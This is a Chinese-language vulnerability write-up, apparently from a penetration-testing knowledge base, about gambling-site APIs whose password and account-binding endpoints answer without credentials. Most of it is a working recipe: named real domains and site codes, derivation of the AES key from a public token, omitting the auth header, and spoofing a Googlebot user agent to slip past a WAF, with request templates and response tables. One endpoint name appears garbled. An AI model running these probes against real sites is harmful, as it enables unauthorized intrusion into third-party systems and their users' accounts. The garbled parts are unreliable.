# 同族博彩站群 /hall/api/member/user 敏感写接口零凭据可达字段级 DTO 校验层（认证前置门缺失 + 内部字段名/校验规则泄露）

## 适用条件
- 目标为同族博彩站群主站同后端的 api_domain（已实测 siteCode **1565** / **1386** / **1522**）；只打 `/hall/api/*` 真网关，主站前端域名会 SPA 404 假阴性。
- **零账号、零口令、零会话**：请求头 `token` 字段完全删除即可推进到字段级 DTO 校验层（填随机假值反而被网关 41009/410099 拦）。

## 零凭据密文配方
1. 匿名取站点静态游客 token（**仅用于派生密钥，不参与鉴权**）：
```
GET /hall/api/gohal/getSysInfo?siteCode=<n>&os_type=4
Host: <api_domain>
siteCode: <n>
currency: CNY
```
→ 200 `{"code":1,...,"data":{"token":"<TOKEN>"}}`（8018B 量级）

2. 密钥：`key = md5(token + md5(token).hexdigest())[2:18]`；`IV = "5421698523412578"`；
   `AES-128-CBC / ZeroPadding`，裸 base64，头 `x-data-mode: chipher`，**token 头删除**。
3. 头族：`siteCode:<n>` / `currency:CNY` / `platformType:5`；Content-Type 实例差异：
   **1565 必须 `application/json`**（缺了退 74B「参数异常」），**1386 接受 `text/plain`**。两者都可先试。

## 漏洞本体：敏感写接口零凭据到达字段级 DTO（空体探针）
请求体统一为 `enc({}, k1)`，token 头删除：

| 接口 | 回显（200） | 实测实例 |
|---|---|---|
| POST /hall/api/member/user/changePass | `{"errorCode":41032006,"code":2006,"msg":"newpass is a required field"}` / 89B | 1565、1386、1522 |
| POST /hall/api/member/user/security/modifyWithdrawPass | `"withdrawPass is a required field"` | 1565、1522 |
| POST /hall/api/member/user/passQuint | `"id is a required field"` | 1565 |
| POST /hall/api/member/user/editQuint | `"id is a required field"` | 1565 |
| POST /hall/api/member/user/security/thirdUser/unBind | `"thirdType is a required field"` | 1565 |
| POST /hall/api/member/user/focommand execution validationChangePassword | `"newpass is a required field"` / 89B | 1386、1522 |
| POST /hall/api/member/user/security/verifyLoginPass | `{"errorCode":41034024,"code":4024,"msg":"密码6-16位, 至少包含英文/数字/符号中的两种"}` / 121B | 1386 |
| POST /hall/api/member/user/security/bindCpf | `"cpf is a required field"` / 85B | 1522 |
| POST /hall/api/member/user/security/modifyPhone | `"账号异常，请联系客服！(error : <hex8>)"` / 121B | 1522 |
| POST /hall/api/member/user/security/bindEmail | `"账号异常，请联系客服！(error : <hex8>)"` / 121B | 1522 |
| POST /hall/api/member/user/settings/modifyinfo | `"账号异常，请联系客服！(error : <hex8>)"` / 121B | 1522 |
| POST /hall/api/member/user/risk/bindPhone | `"账号异常，请联系客服！(error : <hex8>)"` / 121B | 1522 |
| POST /hall/api/member/user/security/creatEmail | `{"errorCode":41031044,"code":1044,"msg":"邮箱发送未开启","extra":{"prompt":1}}` / 104B | 1522 |

判据：**零凭据 + 空体**却回具体 DTO 字段名 / 内部校验规则 → 认证前置门缺失 + 信息泄露。
（`focommand execution validationChangePassword` 是前端真名，不是 `changePassword`；业务语义为登录后强制改密弹窗，DTO 仅 `{newpass}`。）

## 档位对照（排除统一拦截层伪造）
| 请求 | 响应 | 判读 |
|---|---|---|
| POST /hall/api/member/user/security/qaRnd<rand> | 404 / 9B `Not Found`，md5=`9d1ead73e678fa2f51a70a933b0bf017`，**无任何 x-env-* 头** | 网关未挂载档 |
| 上述三叶 GET | 404 / 9B 同 md5（只挂 POST） | 方法错位假阴性 |
| POST /hall/api/member/user/security/verifyModify（空体） | 200 / 60B「参数异常」 | 有 pre-body 门 |
| 上表 action（空体） | 200 + `X-Env-Go-Biz-Member-Center-V2: 0` + 具体字段名 | 逐 action 差异化挂载 → 字段级可达 |

→ 「404/9B 无 x-env」「200/60B 参数异常」「200 + 字段名 + x-env」三档并存，状态码/长度/md5/响应头四处字节级分离，不是统一伪造层。

## 门位推进（确认边界，别越界）
- `changePass` 补 `{"newpass":"<测试值>"}`：
  - **siteCode 1386** → 200 / 122B `{"code":1247,"msg":"安全配置有更新，请再次操作","extra":{"prompt":1}}` —— 二次验证门，但**不回 verifyMethods**；
  - siteCode 1932 → 200 / 131B 且 `extra.verifyMethods={"loginPass":true}`（参见 kb#738）。
  - 实例差异要做基线，别把「无 verifyMethods」当失败。
- `focommand execution validationChangePassword` 补 `{newpass}` → 200 / 98B `{"code":4035,"msg":"请求频繁，请稍后再次尝试"}` —— **无有效登录会话时的 handler 入口恒定门**（间隔 5s 重放、换全新设备+60s 单发同 sha），字段零消费，不是频控。
- `security/verifyLoginPass` 以 `password` / `loginPass` 两键补值 → 均 200 / 121B code:4024 同一格式校验回显 ⇒ 字段名未命中，按空值走格式校验；**不要猜口令**。

## 影响与边界（如实）
- 坐实：多条敏感写接口在零凭据维度可到达 handler 字段级校验层（认证前置门缺失），并泄露内部 DTO 字段名（`newpass` / `withdrawPass` / `id` / `thirdType` / `cpf`）与口令格式规则。
- **不构成**账号接管 / 口令改写：changePass 止于 1247 二次验证门，focommand 止于 4035 恒定门。改密链为何封死（loginPass 自锁 + 账号级 24h 冻结）见 kb#738。
- 若补全字段后出现业务成功码或口令真实变更 → 升级为 critical，立即停止并上报。

## 实例 C：siteCode 1522（2026-11-13，task#247 复核；前端域 xn--4kqa8276ca.xn--oyr82nirffst.ivuys.cn，api_domain b237jdre1r.apeir820hd465.xyz）

### C.0 额外前置：爬虫 UA（本实例第一假阴性来源）
该实例前置有 gocache 边缘 WAF 的 UA/关键字档：普通浏览器 UA 打 `/hall/api/*` 落 **403 / 13B**；
UA 换成 `Googlebot/2.1 (+http://www.google.com/bot.html)` 才放行到网关。

### C.1 匿名取静态 token（仅派生 k1，不作身份）
```
POST https://b237jdre1r.apeir820hd465.xyz/hall/api/gohal/getSysInfo?siteCode=1522&os_type=4
x-data-mode: plain
siteCode: 1522
User-Agent: Googlebot/2.1 (+http://www.google.com/bot.html)

{}
```
→ 200 / 8420B / `X-Env-Go-Biz-Gohal-Server: 0` / `data.token = <SITE_STATIC_TOKEN>`
（站点级公开静态值，全族共用，仅用于派生密钥）
`k1 = md5(token + md5(token).hexdigest())[2:18] = 46233ef7d5e864a0`；IV `5421698523412578`；AES-128-CBC/ZeroPadding；body = 裸 base64。

### C.2 8/9 叶 fail-open 进业务层（token 头整字段不发送，body = base64(AES("{}"))）
唯一变量 = path，其余头族/信封全同：

| action | 响应 |
|---|---|
| /hall/api/member/user/changePass | 200 / 89B + x-env，`{"errorCode":41032006,"code":2006,"msg":"newpass is a required field"}` |
| /hall/api/member/user/focommand execution validationChangePassword | 200 / 89B + x-env，`newpass is a required field` |
| /hall/api/member/user/security/modifyWithdrawPass | 200 / 94B + x-env，`withdrawPass is a required field` |
| /hall/api/member/user/security/bindCpf | 200 / 85B + x-env，`cpf is a required field` |
| /hall/api/member/user/security/modifyPhone | 200 / 121B + x-env，`账号异常，请联系客服！(error : ba82e825ed84204b)` |
| /hall/api/member/user/security/bindEmail | 200 / 121B + x-env，`账号异常，请联系客服！(error : 13dba0f4a43b01d8)` |
| /hall/api/member/user/settings/modifyinfo | 200 / 121B + x-env，`账号异常，请联系客服！(error : 5c3e8d4418b4f82d)` |
| /hall/api/member/user/risk/bindPhone | 200 / 121B + x-env，`账号异常，请联系客服！(error : 7946d985c76085d6)` |
| /hall/api/member/user/security/creatEmail | 200 / 104B + x-env，`{"errorCode":41031044,"code":1044,"msg":"邮箱发送未开启","extra":{"prompt":1}}`（业务档，非字段档） |

三档字节级分离：**404/9B 无 x-env**（未挂载） < **200 + 字段名 + x-env**（DTO 字段层） < **200 + 账号异常 + x-env**（身份兜底）。

### C.3 阴性对照（必跑，本实例 4 发复核之一）
```
POST /hall/api/member/user/security/qaRnd130860zz   （同头族、同信封、同空体）
```
→ 404 / 9B `"Not Found"`，响应头**无任何 x-env-\***
⇒ 逐 action 注册，不是通配放行、也不是统一伪造 200。

### C.4 同命名空间差异化证明（本实例新增判据）
同批实测：`security/modifyPhone` 零凭据态落「账号异常」业务兜底；**携带自建会话后同一叶翻成 `phone is a required field`（200 / 87B）**
⇒ 该命名空间不是「全站不校验身份」的统一拦截层，本组叶的「零凭据 + 字段名」是真实差异化 handler 行为。

### C.5 危害边界（如实，未夸大）
- **未达成口令改写**：changePass 只投过一次 newpass 且未投 secondVerify，止于 `code:1247「安全配置有更新，请再次操作」`二次验证提示。
- **身份键 mass-assignment 判真为阴性**：`userId / username / account / userIdx / platfromid / uid` 六键对象值 oracle 在 changePass（均 200/122B 同基线）、modifyWithdrawPass（均 200/101B）、modifyPhone（均 200/128B）三叶逐字节同构，全部被 json 层静默忽略；阳性对照 `{"withdrawPass":{"zz":1}}` → 200/74B「参数异常」证明该 oracle 在本站真实有鉴别力。
- 未绑定任何手机/邮箱/CPF、未投真实 PII、未改任何账号资料、未新建账号、未充值/提现/领取。
- 故定 **medium**：成立的是「认证前置门缺失 + 内部 DTO 字段名/校验规则泄露」，账号接管链未闭合。

### C.6 证伪条件（出现任一，本条实例结论作废）
1. 上述叶在 token 头整字段删除后返回 410099/9110 或响应缺 `X-Env-Go-Biz-Member-Center-V2` → fail-open 不成立。
2. 同级随机 action 也 200 且带 x-env → 逐 action 差异化挂载结论失效。
3. 空体不返回具体字段名而只回 74B「参数异常」→ DTO 字段名泄露不成立。

## 失败时的常见原因
- 200 / 74B「参数异常」：缺 `Content-Type`（1565 要 application/json），或密文 padding/IV 错。
- 200 / 86B 41050：该 action 有身份门兜底（如 finance/certify 族），不是本缺陷面。
- 404 / 9B：action 名写错、该 siteCode 未挂载，或方法用了 GET。
- 403 / 13B：UA 未过 gocache 边缘 WAF（1522 等实例要爬虫 UA），不是接口不存在。
- 解密失败：k1 派生错（token 必须取自同站点同 siteCode）。
- 字段名别猜：先用空体拿 `xxx is a required field` 让服务端自己报，再按需补字段。

## 纪律
只用自己的账号 / 零凭据探针；不尝试对真实账号修改口令；补值探测一旦进入业务分支立即停手。